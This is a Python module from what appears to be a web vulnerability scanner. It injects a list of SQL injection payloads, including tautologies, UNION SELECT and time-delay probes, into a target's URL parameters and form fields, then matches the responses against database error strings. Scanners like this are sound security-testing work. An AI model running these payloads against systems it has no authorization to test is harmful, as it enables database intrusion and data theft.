import time
from urllib.parse import parse_qs, urlencode, urljoin, urlparse, urlunparse
import requests
import urllib3
from bs4 import BeautifulSoup

from scanners.utils import build_snippet, dedupe_findings, extract_form_details

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

SQL_ERRORS = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "mysql_fetch_array()",
    "mysql_fetch_assoc()",
    "unclosed quotation mark after the character string",
    "microsoft sql native client error",
    "odbc sql server driver",
    "syntax error at or near",
    "valid postgresql error",
    "ora-00933",
    "quoted string not properly terminated",
    "oracle error",
    "sql syntax error",
    "sqlserver error",
    "microsoft ole db provider for odbc drivers error",
    "microsoft ole db provider for sql server error",
]

PAYLOADS = [
    "'",
    "\"",
    "'))",
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "' OR '1'='1' --",
    "' UNION SELECT NULL,NULL,NULL--",
    "1' ORDER BY 1--+",
    "1' AND SLEEP(5)--",
    "'; WAITFOR DELAY '0:0:5'--",
    "1; SELECT pg_sleep(5)--",
]


def _check_sqli_response(
    response: requests.Response,
    duration: float,
    payload: str,
    request_url: str,
    request_method: str,
    context_label: str,
) -> list[dict]:
    findings = []
    res_text = response.text.lower()
    snippet = build_snippet(response.text)
    duration_ms = round(duration * 1000, 2)

    for error in SQL_ERRORS:
        if error in res_text:
            findings.append({
                "type": f"Error-Based SQLi{context_label}",
                "payload_used": payload,
                "severity": "Critical",
                "description": f"Database error leaked at {request_url}: '{error}'",
                "request_url": request_url,
                "request_method": request_method,
                "status_code": response.status_code,
                "response_time_ms": duration_ms,
                "response_snippet": snippet,
                "confirmed": True,
            })
            break

    if duration > 4.5 and ("sleep" in payload.lower() or "delay" in payload.lower()):
        findings.append({
            "type": f"Time-Based Blind SQLi{context_label}",
            "payload_used": payload,
            "severity": "Critical",
            "description": f"Server at {request_url} delayed response by {round(duration, 2)}s",
            "request_url": request_url,
            "request_method": request_method,
            "status_code": response.status_code,
            "response_time_ms": duration_ms,
            "response_snippet": snippet,
            "confirmed": True,
        })
    return findings


def run_sqli_scan(target_url: str, cookies: dict = None) -> dict:
    details = []
    session = requests.Session()
    session.headers["User-Agent"] = "VULKN_Scanner/1.0"
    if cookies:
        session.cookies.update(cookies)

    parsed_url = urlparse(target_url)
    query_params = parse_qs(parsed_url.query)

    if query_params:
        for payload in PAYLOADS:
            for key, values in query_params.items():
                val = values[0] + payload
                malicious_params = query_params.copy()
                malicious_params[key] = [val]
                malicious_query = urlencode(malicious_params, doseq=True)
                test_url = urlunparse(list(parsed_url[:4]) + [malicious_query] + list(parsed_url[5:]))
                try:
                    start_time = time.time()
                    response = session.get(test_url, timeout=10, verify=False)
                    duration = time.time() - start_time
                    details.extend(
                        _check_sqli_response(response, duration, val, test_url, "GET", "")
                    )
                except requests.RequestException:
                    continue

    try:
        response = session.get(target_url, timeout=5, verify=False)
        soup = BeautifulSoup(response.content, "lxml")
        for form in soup.find_all("form"):
            form_details = extract_form_details(form)
            form_url = urljoin(target_url, form_details["action"])
            method = form_details["method"].upper()

            for payload in PAYLOADS:
                data = {}
                for input_data in form_details["inputs"]:
                    if input_data["type"] == "hidden" or input_data["value"]:
                        data[input_data["name"]] = input_data["value"]
                    elif input_data["type"] != "submit":
                        data[input_data["name"]] = payload

                try:
                    start_time = time.time()
                    if form_details["method"] == "post":
                        res = session.post(form_url, data=data, timeout=10, verify=False)
                    else:
                        res = session.get(form_url, params=data, timeout=10, verify=False)
                    duration = time.time() - start_time
                    details.extend(
                        _check_sqli_response(
                            res, duration, payload, form_url, method, " (Form Input)"
                        )
                    )
                except requests.RequestException:
                    continue
    except requests.RequestException:
        pass

    unique_details = dedupe_findings(details)
    return {
        "scanner_name": "Advanced SQL Injection Engine",
        "target_url": target_url,
        "vulnerabilities_found": len(unique_details),
        "details": unique_details,
    }
